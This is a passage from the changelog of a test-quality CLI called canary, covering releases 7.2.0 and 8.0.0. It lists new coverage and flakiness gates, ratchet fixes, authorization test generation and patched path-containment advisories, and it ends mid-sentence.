- **Guardian keeps the highest lcov hit count when a file recurs** (#1004).
  Concatenated shard reports let the last record win, so a line one shard hit
  could read as uncovered. The max is kept, as the Cobertura reader already did.
- **A dynamic `import()` or `import.meta` line no longer makes a file a barrel**
  (#994). The guardian treated such files as pure re-exports and dropped their
  untested-code findings.
- **A reason-less `canary:allow-untested` pragma no longer clears the gate**
  (#993). Trailing whitespace or only a comment closer after the token counted
  as a reason, so the finding was suppressed and a `hard` gate exited 0. The
  documented form is `canary:allow-untested <reason>`; without a reason the
  finding stands.
- **`canary guardian precision --days` and `guardian watch --interval` reject
  non-numeric, zero and negative values** (#998). `--days abc` crashed with a
  raw `RangeError` and `--interval abc` polled in a tight loop. Both are now
  usage errors (exit 2).
- **`canary ticket-update` exits 1 on a non-array `passed_names` or
  `failed_names`** (#1001). It threw a raw `TypeError` stack instead of the
  `Could not read result file` path.
- **`canary upgrade` targets npm and reports the real error** (#1052). It
  upgraded the discontinued pipx package `canary-test-ai`, printed "pipx not
  found" for any failure, then fell back to a pip that cannot exist in a pipx
  venv. It now runs `npm install -g canary-test-cli@latest`, says a binary is
  missing only when it is, prints the tool's own stderr on failure (on stderr),
  and no longer reports "Already up to date" after a successful upgrade.
- **`canary guardian pr-check --format json` prints clean JSON when every unit
  is skipped** (#940, #945). On the abstain path (exit 3) the gate summary and
  remediation text went to stdout ahead of the JSON, so stdout could not be
  parsed. They now go to stderr, as on the scored path. The JSON is unchanged.

### Security

- **Lockfiles pin patched versions of two runtime dependencies with published
  advisories** (#1166, #1167; #1173, #1174). `fast-uri` 3.1.8, reached through
  `ajv`, fixes
  [GHSA-hrr3-gc8f-f4qj](https://github.com/advisories/GHSA-hrr3-gc8f-f4qj)
  (inconsistent host case normalisation, medium). `proxy-addr` 2.0.8, reached
  through `express` in the MCP SDK, fixes
  [GHSA-jqcg-44mw-7w3h](https://github.com/advisories/GHSA-jqcg-44mw-7w3h) (IP
  spoofing via an IPv4-mapped IPv6 trust subnet, critical). npm does not publish
  a package's lockfile, and both ranges already admit the fixed versions, so a
  fresh install of any canary release resolves them; an existing install should
  refresh its own lockfile.

## [8.0.0] - 2026-09-15

> **Breaking:** `canary guardian collect-adjudications` is removed (see
> **Removed**). Guardian precision is now derived on demand from merged PRs (ADR
> 0025). This release also patches two published security advisories:
> `canary-test-cli < 8.0.0` is affected (see **Security**).

### Added

- **`canary analyze gh-flaky`: a Re-run can no longer hide a flake** (#884,
  #920). Reads GitHub Actions runs for two signatures: a same-SHA outcome flip,
  and a rerun-to-green whose earlier attempt failed (from
  `/actions/runs/{id}/attempts/{n}`). An earlier attempt it cannot read, or a
  run with no attempt number, gives `flake-signal-unverifiable` (exit 3), never
  a zero. Every zero names the signatures it was verified against, and a
  truncated run window or malformed row is disclosed.
- **`canary ci-ready`: a deterministic scorer for the canary-ci-ready skill**
  (#885, #914). It runs the skill's five checks with its thresholds. A check
  with no input reports `skip` and names what is missing. Verdicts follow the
  gate contract: `abstained` exits 3, `not-ready` exits 1, `incomplete` and
  `ready` exit 0.
- **Guardian coverage-delta: flags coverage regressions on units a PR touches**
  (#606, #881). `pr-check --base-coverage <lcov>` compares head and base
  coverage per touched unit. Without a base report it states `head-only`; it
  never implies there was no regression.
- **`canary-screech` skill: a cross-run broken-main siren** (#882).
- **Perf ratchet: growth of already-flagged findings is annotated** (#854,
  #869). Advisory `::warning` when a flagged `(file, rule, subject)` grows. It
  never fails the gate.
- **`vacuity-check` VAC-005: trivially true presence on a bystander** (#870).
  VAC-003's mirror image: a test whose every assertion is `toBeDefined()` /
  `toBeTruthy()` / `assert x is not None` on a value the test built itself
  before the target ran passes for any implementation, including a deleted one.
  The rule only fires when it can prove the subject is a bystander, so a name
  bound in a hook or through the target's return value is left alone. Measured
  on canary's own 3,626 tests: 0 findings, and every other rule's count is
  unchanged. `VAC-004` stays reserved for the drafted self-excusing-skip rule.
- **`permission-matrix` existence probes** (#857, phase 2). A denied caller must
  not be able to tell a real record from a missing one: a 403 next to a 404
  confirms a named person is in the system. List lookup endpoints under
  `existence_probes:` and every denied cell also compares the real record with
  `CANARY_ABSENT_ID` on status and body shape (sorted JSON keys). A probe naming
  an undeclared endpoint is a model error, not a skip. Timing is deliberately
  out of scope for generated tests (a flake generator).

- **`canary scaling-curve` — how does cost grow with input?** (#856). Fixed-size
  load tests cannot see an O(n·m) component; the growth exponent can. Fits the
  log-log slope of a metric across input sizes, classifies it
  (`LINEAR_OR_BETTER` / `SUPERLINEAR` / `STRONGLY_SUPERLINEAR`), reports the
  knee, and extrapolates with `--target` (labelled as an extrapolation). Reads a
  points file, or runs the ladder itself with `--run <k6-script> --sizes ...`.
  Advisory; exits 3 with `INSUFFICIENT_DATA` on fewer than 4 sizes, under an 8x
  span, noisy repeats, a poor fit, or a metric the run never emitted.
- **`canary permission-matrix <model.yaml>` — server-direct authz tests from a
  declared grid** (#857). Roles × endpoints are declared by a human (`allow`,
  `deny`, `own-tenant`), expanded across every acting × target tenant, and
  emitted as Playwright `request` tests that bypass the UI — where cross-tenant
  reads and UI-only role checks hide. An undeclared cell or unknown value is
  named, emitted as `test.fixme`, and exits 3; nothing defaults to allow or
  deny. Credentials come from `CANARY_TOKEN_<ROLE>_<TENANT>`, never the model.

- **`canary batwoman --issue N [--json]` — closure auditing** (#749). GitHub
  closes an issue when a merged PR body matches `Closes #N`: a string match with
  no denominator, checking neither that the fix works nor that it ever ran.
  Batwoman answers the second question per changed file, and names the files it
  could not answer for. Five statuses -- `exercised`, `not-exercised`,
  `abstain`, `no-probe`, `not-applicable` -- always printed with counts that sum
  to the changed-file total, with no `assessed` figure and no success token
  anywhere in either output path. Three probes ship: `workflow` (decided by run
  history, with the `on:` block explaining a dormant one), `workflow-script`
  (resolved statically to its callers, abstaining when nothing references it),
  and `no-execution`. Advisory: `.github/workflows/batwoman.yml` runs it on
  every push to `main` and never fails a build. The first skill in the repo to
  require the network, stated as a property on the axes of ADR 0015 rather than
  as a tier; ADR 0016 records the two unrelated meanings of "persona" it uses at
  once, and ADR 0017 the probe registry and why `abstain` is not `no-probe`.
- **`CONTRIBUTING.md`, disclosing that fork PRs cannot currently be merged**
  (#843). `No removed-symbol or proprietary leaks` is a required check whose
  denylist comes only from a repository secret, and GitHub does not pass secrets
  to fork-triggered runs — so on this public repo the gate correctly abstains
  and fails, and no fork PR can ever go green. Nothing said so. The new file
  states it up front, explains why the gate is right to fail, and says how to
  land a change in the meantime; everything else points at `AGENTS.md` rather
  than restating it. `ts/test/contributing-fork-note.test.ts` couples the
  warning to the workflow trigger that makes it true, so it retires itself when
  #843 lands instead of becoming a stale notice.

### Removed

- **BREAKING: `canary guardian collect-adjudications` is removed** (ADR 0025,
  #938, #932). Reaction-based adjudication read an input nobody produces: 0
  reactions across 290 guardian sticky comments, no workflow ran collection, and
  its records were written to a gitignored directory that vanished with the
  runner. Scripts calling `collect-adjudications` now fail with an unknown
  command. `pr-check` no longer reads reactions inline, and `precision` no
  longer reads `.harness/analyses/` (its hidden `--analyses-dir` flag is gone,
  as is `harden-gate`'s).

### Fixed

- **Guardian weak-test no longer flags correct tests** (#929, #942). A test
  block whose end the diff doesn't show is skipped instead of judged, so an edit
  inside an existing test with its `expect` out of view no longer reads as
  assertion-free. JS/TS now recognizes `assert*(` helpers, and a same-file
  helper whose body asserts counts as an assertion.
- **Coverage-delta now runs in CI** (#930, #934). Pushes to `main` upload
  `ts/coverage/lcov.info` as an artifact, and the PR guardian job resolves the
  artifact for its merge base and passes `--base-coverage`. Before this, every
  run was `head-only`. Verified on a real PR: a planted regression reported
  "coverage fell 97.4 points on a file this change touches".
- **Guardian no longer overwrites a human's comment** (#931, #935). The sticky
  comment is matched only when its body starts with the marker AND guardian's
  own identity (`github-actions[bot]`, or a configured app) wrote it. The newest
  match wins. The 403 notice names the permission failure instead of assuming a
  fork PR.
- **Perf ratchet compares finding identities, not counts** (#850, #853). A PR
  that removed one finding and added another no longer read as net zero.
- **Test-duration ratchet requires an absolute slowdown before it fires** (#833,
  #845). A firing must clear 2000ms of absolute slowdown, so contended spawns
  stop returning different verdicts for the same tree.
- **Static linter: strings are blanked by UTF-16 unit** (#861, #867). An emoji
  inside a literal no longer shifts every later test name out of alignment.
- **Cobertura reports: comment stripping is CDATA-aware** (#897). Hits stay
  bound to the right file.
- **Guardian: quoted diff paths are decoded** (#896), so changed files with
  non-ASCII names are no longer invisible to the gate.
- **Guardian: a zero-match coverage abstention names its cause, and CI diffs the
  PR head instead of the merge ref** (#883, #917).
- **`company-knowledge`: a mistyped `internal_doc_urls` warns** instead of being
  silently dropped (#893), and **`init --force` starts from scratch** instead of
  rewriting the old config (#894).
- **`ticket-update` no longer crashes on a non-object report JSON** (#895).
- **`vacuity-check`: a local's body ends at its own statement**, so a bystander
  in the test body can no longer silence VAC-003 (#871, #901).
- **Doc-link check: scans the Markdown git tracks**, so dot-directories cannot
  fall out of the denominator (#887, #902).
- **`roadmap-groom` reports rows whose tracker issue already closed or merged**
  (#879, #903).
- **`heal-test` honors `--no-pattern`** instead of rewriting the file anyway
  (#898).
- **`canary vacuity-check` no longer prints a several-thousand-character
  summary** (#860). Skips are counted per reason on the summary line; the
  per-test list (now `file:line` plus a title capped at 80 chars) moves behind
  the new `--verbose` flag and stays in `--json`. A mis-parsed title can no
  longer inline raw test source into the output.
- **The test duration ratchet no longer fires on a contended spawn** (#760). The
  load factor is a median, so it cannot see contention that lands on one test at
  a time -- on the runner, half the tracked tests ran faster than recorded while
  a handful each took a 200-755ms penalty, on tests whose whole recorded
  duration is one 80ms process spawn. A firing must now also clear 2000ms of
  absolute slowdown. It is a conjunction, not a wider ceiling: it can only
  suppress a firing near the floor, and above the floor the 2.5x rule binds
  exactly as before.
- **A monorepo migrate report names the suites it walked** (#504). The workspace
  walk landed in #586, but when the packages disagreed the scalar collapsed to
  `Framework: unknown` and the follow-up said "no config file, dependency, or
  language marker matched a known framework" — of a run that had just matched
  two package configs, with the "Would Create" note adding that the project
  "already has all Canary config files". `migrate` now prints a `## Workspace`
  section listing every package finding beside the scanned denominator,
  attributes the abstention to the disagreement it actually found, offers the
  per-package route by name, and resolves a `--framework` override's shape from
  the package that declares that framework — the root-only playwright refinement
  reads zero spec files when the specs live in `apps/*-e2e/tests/`.

### Changed

- **Guardian no longer treats shell scripts as program source** (#933). `.sh`,
  `.bash`, `.zsh`, `.ps1` and `.psm1` are gone from the source floor, so a
  changed ops or seed script no longer draws an unsatisfiable "no test file
  references" heuristic finding. Coverage- and graph-verified findings on shell
  files still fire.
- **`canary guardian precision` is derived from merged PRs** (ADR 0025, #938).
  It rebuilds adjudication on demand from GitHub: each guardian sticky's first
  and last revision (GraphQL `userContentEdits`), and the
  `canary:allow-untested` suppressions in the merged diff. A covered finding is
  a true positive, `// canary:allow-untested fp: <reason>` is a false positive,
  and intentional, ambiguous and unresolved findings are counted but excluded.
  Precision is `unknown (N < 30)` below 30 adjudicated findings, and PRs with no
  edit history or an unparseable sticky are counted, not dropped. It needs
  `--repo` (or `GITHUB_REPOSITORY`) and `GITHUB_TOKEN`; `--days` bounds the
  window (default 14). A weekly advisory workflow, `guardian-precision.yml`,
  writes the report to its step summary.

- **Perf ratchet judges a PR on its own merge-base delta** (#812). The perf
  ceiling in `.harness/perf-baseline.json` reached zero headroom on 2026-09-09
  (233 measured against 233), at which point any PR adding a single
  function-length finding failed `validate` whatever its own diff did — the #703
  pathology, which the entropy ratchet had already fixed and the perf ratchet
  had not. `scripts/perf-ratchet.mjs` now takes `--base-report` and fails on the
  violations the branch introduced against the commit it branched from; the
  absolute ceiling stays as a backstop, and `harness-quality.yml` scans the base
  tree in a `$RUNNER_TEMP` worktree with the same resolved CLI. A base scan that
  produced nothing, or collapsed implausibly, abstains rather than degrading to
  the absolute rule.
- **Guardian: one headline per coverage cause** (#928, #936). A run with no gaps
  now says why coverage didn't verify something, instead of a generic "⚠️
  coverage was unavailable":
  `✅ nothing to test: only non-executable lines changed`,
  `⚠️ not coverage-checked: N files outside instrumented trees`,
  `⚠️ coverage report stale: N changed files missing from it`, or
  `✅ nothing to test: no source files changed` (docs, tests or config only;
  still exits 3, and the sticky comment is updated so an earlier ⚠️ can't
  linger). Config/data files (`.json`, `.yml`, `.toml`, …) no longer count
  toward the coverage denominator; they are skipped as `non-source`. The
  coverage notice appears once, instead of again in the footer.
- **Guardian weak-test findings name the test and its lines** (#929, #942):
  `added test "<title>" (Lx–Ly) asserts nothing`, one row per weak test.
- **Docs coverage: the fixed 3% floor is replaced by a merge-base ratchet**
  (#865, #868). A PR fails only when a file documented at the base loses its
  documentation; adding undocumented files no longer fails a PR that removed
  nothing.

### Security

- **MCP server: `write_test_file` and `run_tests` are confined to the working
  directory** (#916,
  [GHSA-xh7m-4j2q-5fcc](https://github.com/bop-clocktower/canary/security/advisories/GHSA-xh7m-4j2q-5fcc)).
  Absolute paths, `..` climbs, symlinked parents and escapes that only appear
  after extension inference are all rejected, and nothing is written.
- **Migrator: symlinks are resolved before the overlay template containment
  check** (#915,
  [GHSA-w687-29vw-cr45](https://github.com/bop-clocktower/canary/security/advisories/GHSA-w687-29vw-cr45)).
  A workflow template that symlinks outside the skill directory is refused.
- Both advisories now name the published package, `canary-test-cli`: `< 8.0.0`
  is affected and **8.0.0 is patched**.

## [7.2.0] - 2026-09-08

### Added

- **Test duration ratchet** (#760). `scripts/test-duration-ratchet.mjs` records
  an expected duration per slow test and fails when one gets materially slower —
  the pairing #760 asked for alongside the 30s `testTimeout` raise, which is
  otherwise a ~10x window in which a real slowdown is invisible (nothing in
  either suite runs over ~3.1s idle). Each run derives its own load factor from
  the tracked tests themselves, so contention raises the ceiling with the noise
  instead of producing a flaky red, and the gate ABSTAINS (exit 3) rather than
  guess when its control group is under 10 tests, the runtime differs, or the
  run is too contended to compare. Wired non-blocking-on-abstention in the
  `agents/skills` job; an abstention is reported as a warning that the run
  verified nothing, never as a pass.

- **`canary-strix` ships the leak scan as a skill consumers can run** (#799).
  The scan lived in `scripts/`, which is not in the published package's `files`,
  so its only callers were this repo's own `docs-lint` workflow and pre-commit
  hook — a consumer could neither run it nor add a term to it. It is now
  family-shaped like the four deterministic detectors: `cli: scripts/cli.mjs`,
  `--json`, the 0/1/2/3 exit contract, `requires: [node>=20]`.

  It scans commit **authorship** as well as file contents, which is the half a
  file scan can never reach: an author-field identifier is metadata, so no
  content scan sees it.

- **The katana quarantine ledger records why a test is out, not just how it
  left** (#771, #781). Schema v2 adds `cause`, `issue`, and `expiry`, and the
  ticket a quarantine waits on is read from a `Ticket:` trailer (`Bug:` and
  `Tracked:` accepted, last wins) and recorded **verbatim** — a key, a URL, or
  several — because katana cannot know one org's tracker from another's.

  `cause` and `reason` stay separate on purpose: `reason` is derived from the
  commit subject, `cause` is asserted
  (`flaky | product-defect | blocked-data | obsolete`). Collapsing them would
  dress an auto-derived string up as a claim someone stands behind.

- **`canary skills run` can invoke a skill that ships no script** (#756). The
  dispatcher tier harness has and canary did not: 14 of canary's 21 skills carry
  no `cli:`, and every one of them used to exit 2 for any orchestrator, CI step,
  or sibling skill that tried to invoke it.

  Canary has no agent runtime and does not grow one here. Dispatch resolves the
  skill and returns its executable contract — identity, `requires`, and the
  SKILL.md body with the frontmatter stripped — stamped
  `determinism: agent-applied` against `deterministic` for a `cli:` skill, so a
  consumer merging findings across skills can always tell an agent's reading of
  a ruleset from a scanner's output. `--json` emits that payload.

  It is deliberately **not** gated by `--allow-executable-skills`: that flag
  guards spawning a cloned overlay's code, and dispatch spawns nothing. Gating
  it would leave the 14 skills unreachable in exactly the non-interactive
  contexts the issue is about. A skill that cannot be dispatched (unreadable
  SKILL.md, or all frontmatter and no body) exits 2 with the reason — never an
  empty result that reads like a run which found nothing.

  **Deferred:** actually executing a prose skill's workflow. That needs an agent
  runtime, and inventing one inside a CLI would have canary claim answers it did
  not compute.

- **`canary-cassandra` ships a CLI** (#755), so all four Tier-0 detectors are
  wireable rather than three. `cli: scripts/cli.mjs` with the sibling argument
  surface (`[-h] [--json] [--strict] [--] [path ...]`), the sibling `--json`
  envelope (`schema_version`, `findings[]` of
  `{file, line, rule_id, severity, snippet, why}`, `summary`), and the family's
  exit codes — advisory 0, `--strict` findings 1, collapsed denominator 3.

  It delegates detection to the engine's existing `core/vacuity-scanner` rather
  than carrying a second copy of the rules. That module's own docstring records
  why: #605 accepted that `static_linter` and `quality_scorer` already overlap,
  and a third half-enforcer would be the real defect. A hand-copied scanner
  would have traded #755's asymmetry for two detectors that disagree. The
  test-file collector moved to `core/test-files` for the same reason, so both
  doors report the same denominator.

  Cassandra's summary adds `tests_checked` alongside `files_scanned`: files
  matched but holding zero tests is the subtler zero, and a file-counting
  summary prints a healthy number over it.

### Changed

- **Retracted the "`excludePatterns` cannot reach a dot-directory" claim**
  (#728). `AGENTS.md` and `ts/test/entropy-exclude-patterns.test.ts` both
  recorded, as measured fact against CLI 11.1.1, that no `excludePatterns` entry
  could suppress findings under a dot-directory the analyzer does not already
  skip. It is false. The eleven-row table behind it was taken at a
  long-lived-working-directory baseline of 346 — a number unresponsive to the
  config under test — and the upstream report carrying it
  (`Intense-Visions/harness-engineering#1345`) was withdrawn by its own author
  as NOT_PLANNED. Re-measured in a fresh worktree at `29ad0f2` on CLI 12.4.0 and
  12.2.0: a `.kiro` probe reads 147 unexcluded and 145 excluded against a 145
  baseline. The dot-directory is still _walked_, so the `DEFAULT_SKIP_DIRS` half
  stands. `.kiro/**` and `.remember/**` remain out of `harness.config.json`, but
  for a corrected reason — they are untracked machine-local paths whose
  suppression can never be demonstrated in CI, not because an absent directory
  makes the pattern vacuous.

### Fixed

- **Seven skill CLIs truncated a large `--json` payload while still exiting 0**
  (#791). They ended with `process.exit(main(...))`, and `process.exit()`
  terminates without waiting for stdout to drain. When stdout is a pipe rather
  than a TTY — every CI step, every `| jq`, every orchestrator call — writes are
  asynchronous, so the document was cut at the pipe buffer and the process still
  reported success.

  Measured on `canary-blackhawk` over a 400-file corpus, same tree, same minute:
  `process.exit(main(...))` delivered **131072 bytes** — the pipe buffer,
  exactly — and exited 0; `process.exitCode = main(...)` delivered the whole
  **175271-byte** document and exited 0. A consumer reading exit 0 got either a
  parse error it blamed on itself, or a valid-looking prefix.

  It fires precisely on the large runs where the findings matter most, so the
  CLIs that had not misbehaved yet were not safe, merely small. All nine now set
  `process.exitCode`, and a conformance test fails the build if
  `process.exit(main(...))` returns.

- **`canary-instrument` wrote `url: ""` on every request while announcing the
  artifact was written** (#782). `run.json` exists to answer "which test hit
  which endpoint", so a URL-less artifact reads as "no endpoints exercised" and
  renders a clean 0% as though it were a measurement. The span reader was on
  pre-1.23 OpenTelemetry semantic conventions (`http.url`, `http.status_code`),
  which the auto-instrumentation this skill tells consumers to install does not
  emit; it now reads the conventions a real captured span carries.

- **The strix denylist leaked comment prose past a comma** (#818). Splitting on
  `[,\n]` happened _before_ comment fragments were dropped, so any fragment
  after a comma on a `#` line survived as a scan term. On this repo's own
  denylist that was **15 terms scanned against 7 real ones** — 8 phantoms, one
  of them the words "and on a", which raised three findings on a clean `main`.

  Both harms matter, and the second is the worse one: a leak gate that cries
  wolf on the word "and" stops being read, and an inflated denominator makes the
  scan look like it covered more than it did.

- **Five of nine `cli:` skills had no documented command anyone could run**
  (#707). #487's checker worked on its first run and what it reported was a
  denominator problem: 4 examples executed out of 33. A skill in that state can
  break in every documented way and CI stays green, which is the false-green
  shape the check was built to close.

  Two changes. A code-bearing skill whose documented commands are all unrunnable
  is now a FINDING (`no-executable-example`) rather than a bare abstention — a
  finding outranks abstention because it proves the corpus was inspected and
  names the skill responsible. And the five skills it named (`canary-cassandra`,
  `canary-fail-fast`, `canary-shadow`, `canary-strix`, `canary-test-reporter`)
  each gained a placeholder-free `--help` example. Measured: executed **4 → 9**,
  findings 1 → 0. `canary-shadow`, which documented no command at all, has one.

  The unverifiable bucket was also two facts wearing one number — "nobody could
  run this" and "this was never meant to be run" — and merging them hid the real
  gaps inside the pile. `<!-- canary:illustrative -->` above a fence declares
  the second, and the summary line, `--json`, and the CI annotation all report
  `executed / illustrative / unverifiable / total` separately. Marking is not an
  escape hatch: it changes one block's reason and never the executable rule, so
  a skill cannot mark its way to green.

  Not the finish line, and the issue said so first: 40 examples remain
  unverifiable. They are now readable rather than a pile — 32 are real
  side-effecting commands and 8 carry placeholders.

- **The entropy ratchet blamed whichever branch merged second** (#703). The
  ceiling in `.harness/entropy-baseline.json` is an absolute total, which makes
  headroom a shared budget no branch can see: measured off one `main` in a
  single session, batch C reported 296 and batch B 297 against a 297 ceiling —
  both green, both honest — and the merge of the two reported 299 and failed.
  Merge order decided who got blamed for findings neither of them individually
  caused, and with headroom that thin the gate effectively capped the repo at
  one in-flight PR touching `src`.

  `scripts/entropy-ratchet.mjs` now takes `--base-report` and fails on the delta
  a branch introduces against **its own merge base**, which is order-independent
  and visible to the author. `harness-quality.yml` scans the base tree in the
  same job with the same resolved CLI — a count is only comparable to another
  count from the same analyzer, and this one has moved 24 and then 110 findings
  across CLI minors with no code change at all.

  The absolute ceiling stays as a backstop, so a long run of +0 merges still
  cannot walk the total upward, and raising `maxFindings` to make a failing
  check pass remains the one forbidden move. A base report that carries no
  contract line ABSTAINS (exit 3) rather than degrading to the absolute rule: a
  base that could not be measured is not a base of zero. Not closed by this —
  `measuredCount` is still refreshed by hand, and the same staleness in
  `.harness/arch/baselines.json` (#689) is untouched.

- **`canary skills list` could not see any bundled skill from an installed CLI**
  (#757). It reported `No skills found.` from the repo root, from a clean
  worktree, and from `agents/skills/claude-code/` itself — the directory holding
  21 `SKILL.md` files.

  It was never a cwd bug, which is why standing inside the skills directory
  changed nothing: bundled discovery resolves relative to the **engine's own
  compiled location**, three directories up from its `core/` module. In the
  published package that is `<pkg>/agents/skills`, and `package.json#files`
  shipped `bin/` and `dist/` only. The root the engine looked in had never
  existed in any install. `npm/scripts/build-engine.mjs` now stages the skill
  tree there and fails the build if it stages zero, and `files` publishes it.

  The message was the second defect. A count of zero is an abstention unless the
  denominator is stated, so an empty discovery now prints the abstention line
  and names all four search roots with whether each one even existed — and calls
  out a missing bundled root as an install problem rather than an empty repo.

- **`guardian pr-check` states what it diffed** (#761). Every surface — the
  sticky PR comment, `--format json`, and the terminal output — now carries a
  provenance line: `Diff: <base>...<head> (N files, via <origin>)`.

  The `--emit-analysis` record carries the same block, at **schema 1.3**
  (additive; 1.1 was `coverage`, 1.2 `skipped`). That surface matters most and
  is the easiest to forget: the archived artifact is where a questioned run gets
  diagnosed weeks later, and `checked: 43` is uninterpretable without the
  endpoints that produced it. The run in #761 left its own uploaded artifact in
  exactly that state.

  **The abstain surface carries it too** — the exit-3 payload and the human
  summary both state the range. That is the surface the #761 narrative names as
  the real failure: the run in question _should_ have abstained. Without the
  range, "correctly abstained on a docs-only PR" and "abstained because the diff
  was wrong" are the same output.

  `fileCount` is deliberately captured **before** the skip / test-path /
  type-only filters, so it can disagree with `checked`. That disagreement is the
  feature: a reviewer checks it against the file list GitHub shows them, so it
  must count what guardian was handed, not what it went on to score.

  The failure that earned it, in a consumer repo: a PR whose entire diff was
  **one markdown file** was analyzed as **43**, and guardian reported six files
  the PR never touched. CI had checked out the `pull_request` **merge ref** —
  the base branch merged with the PR head — so the triple-dot merge base
  degenerated to the base sha itself (it is an ancestor of the merge commit) and
  the range swept in every commit merged into the base branch since. Nothing on
  the surface contradicted it: the comment named only the HEAD side, through
  finding permalinks, and never said what it diffed _against_ or how many files
  it saw. A reviewer who knows their PR is one file can now see `43 files` and
  stop reading the rows.

  The line prints on **every** comment, clean or not. A line that appears only
  when something is wrong teaches readers to skip it when it does appear — and
  the run that motivated this had findings, so a problem-gated line would have
  stayed hidden precisely when it was needed.

  `pr-check` also now **detects the merge-ref shape directly** rather than
  inferring it: on a `pull_request` event the payload states the PR head sha, so
  a checked-out HEAD that differs from it is diffing something else. That is
  reported as a `::warning::` and on the provenance line, and deliberately does
  **not** change the exit code — the caller owns the checkout, so guardian says
  so and carries on. When either side is unknown it makes no claim, because
  undetectable must never render as detected-clean.

  Not fixed here, and tracked in #761: on that run the wrong diff also
  **defeated the zero-denominator guard**. The PR was docs-only, no lcov
  existed, and the run should have abstained ("verified zero items; this is not
  a pass"). Abstention requires zero findings-eligible units — the phantom files
  supplied findings, so a run that verified nothing headlined a finding count
  instead. Guardian is disabled in that consumer repo until that closes and the
  dogfooding bar in #761 is met.

- **CI signal hygiene: three checks that lied in three different ways** (#769,
  #698, #693). None of the three could stop a merge, which is what they have in
  common and why they were batched — each one teaches a reader to trust a
  surface that is not telling the truth.

  **The permanently-red `Vercel` status is suppressed** (#769). It reported
  failure on every PR and on `main` from 3659ea9 onward, because canary is a CLI
  and skills toolkit with no deployable web surface and a connected Vercel
  project has nothing it can build. It was never a required context, so it
  blocked nothing — and that is the harm: a check that is _always_ red is
  indistinguishable from one that is red because something broke, so it trains
  every reviewer to skim past a red X. `vercel.json` now declares
  `git.deploymentEnabled: false`, the documented lever that makes the Git
  integration skip creating a deployment at all. **Disconnecting the project is
  still the correct end state and can only be done from the Vercel dashboard** —
  the repo-side half is the durable one, since it travels with forks and cannot
  be undone by a click nobody sees.

  It also exposed a real gap: `ts/test/workflow-false-green.test.ts` enumerates
  checks by parsing workflow YAML, so a status posted by a **GitHub App** is
  outside its denominator by construction, and any app can add a permanently-red
  context that nothing in the repo accounts for. `.github/required-checks.json`
  grows an `externalStatuses` section for exactly that class, and the suite now
  asserts it is non-empty, that every entry names a producer and a reason, that
  no entry double-classifies a workflow-produced check, and that an entry
  claiming a repo-side suppression actually carries the file — the suppression
  is asserted, not the note about it.

  **The "Architecture Enforcer" check is renamed to what it does** (#698). Its
  job ran `harness check-deps` and `harness validate`; neither reads
  `.harness/arch/baselines.json`, so the check named for the architecture
  ratchet never ran the architecture ratchet. That is the direct cause of the
  "gate disagrees with itself" symptom in #678 — CI green here while a local
  `harness check-arch` exited 1 with 21 threshold violations. Both were correct;
  only the name said otherwise, and a wrong name is the most durable false-green
  of the set because, unlike a wrong number, it never looks anomalous. The
  workflow is now **Dependency & project validation** and the job — and
  therefore the required status context — is `deps-and-validate`. The workflow
  file keeps its name: it is referenced from AGENTS.md, ADR 0011, two guides,
  the manifest and two suites, and renaming it would also discard the run
  history. The rejected alternative, making the name true by adding `check-arch`
  here, stays rejected: 21 pre-existing violations would block every merge,
  which is a separate decision that must not ride along with a rename.

  The context string is a **required** entry in ruleset 16189198, so the
  workflow, `.github/required-checks.json` and the ruleset had to move together
  and the ruleset edit is a manual `gh api` step — a required context that no
  longer reports blocks every PR forever.

  **`entropy.drift.docPaths` is widened past `docs/**` + READMEs** (#693). Left
  unset it defaults to `docs/**/*.md`, `README.md`, `**/README.md`, which put
  `AGENTS.md`, `CHANGELOG.md`, `CLAUDE.md`, `STRATEGY.md`, `DEPLOY_CHECKLIST.md`
  and all 21 `SKILL.md` files outside the drift gate's denominator — the
  surfaces that describe how to operate this repo, none of them read by the gate
  that exists to keep documentation honest. It was blocked on #686 (fence-blind
  links, emoji-heading anchors); #686 is closed and the fence fix shipped in CLI
  11.2.0, so the false-positive wave it predicted does not arrive.

  **Measured before and after, per the issue's acceptance:** `harness cleanup`
  reports **136 findings before and 136 after** — `dead-code` 136, `drift` 0,
  `patterns` 0 under both. The ratchet is untouched at `maxFindings: 145` and no
  baseline was refreshed.

  **Why the number did not move was the finding, and it has since changed.** A
  zero delta on a widened denominator is the shape of a detector that did not
  widen, so it was probed rather than assumed. At CLI 12.2.0 the probe showed
  the widening was inert: `harness cleanup` — the command CI and the ratchet
  actually run — hard-coded `docPaths: [join(docsDir, '**/*.md')]` and never
  read `entropy.drift.docPaths`, so the config was correct and had no effect,
  and no README anywhere was in the CI drift denominator either (#788).

  **Fixed upstream at CLI 12.4.0, and re-probed rather than taken on trust.**
  The key is now honoured on the CI path. An identical dead link appended one
  file at a time to a clean tree reporting drift 0 is reported for
  `docs/CANARY_STATE.md` (the control), `AGENTS.md`, `STRATEGY.md` and
  `agents/skills/claude-code/canary-katana/SKILL.md` — and, the row that
  actually carries it, is **not** reported when `AGENTS.md` is deleted from
  `docPaths`. Three surfaces firing would look identical if the CLI had merely
  widened its hard-coded default; removing one entry and watching its planted
  link go quiet is what proves the config is what widened the denominator. So
  the acceptance number stands as a real measurement: the widening added **0**
  findings across `AGENTS.md`, `CHANGELOG.md`, `CLAUDE.md`, `STRATEGY.md`,
  `DEPLOY_CHECKLIST.md` and all 21 `SKILL.md` files. #788 is closed.

  `scripts/check_doc_links.mjs` stays regardless — 254 Markdown files, no path
  allowlist, strict-at-zero in the blocking suite, exit 3 on an empty walk. It
  does not move when the harness CLI floats, and the CLI has now moved this
  check's behaviour five releases running.

  `ts/test/entropy-doc-paths.test.ts` pins the declared list against what is on
  disk, because an allowlist's denominator shrinks silently: it fails when a
  root-level Markdown file, a `README.md` or a `SKILL.md` exists that no glob
  matches, fails on an empty list, and fails on an empty walk. Adding
  `docs/runbooks/` or a new skill now fails at the desk instead of joining an
  invisible unscanned pile.

- **The typecheck gate now covers the test tree** (#759). `npm run typecheck`
  ran `tsc -p .` against a config declaring `"include": ["src"]`, so all 150+
  files under `ts/test/` sat outside a required gate: a type error in a test
  could not fail CI, and a `@ts-expect-error` in a test was decoration, since
  nothing compiled it to check the error it claimed to expect ever occurred.

  The gate now reads a new `ts/tsconfig.check.json` — the build config stays
  emit-shaped (`rootDir: src`, `outDir: dist`) and so cannot also cover `test/`.
  Widening it surfaced **71 pre-existing type errors**; 10 were in
  `test/fixtures/`, which is deliberately-broken sample input for the scanners
  and is the config's one exclusion, and the remaining **61 across 18 files are
  fixed here** — mostly unchecked index access under `noUncheckedIndexedAccess`,
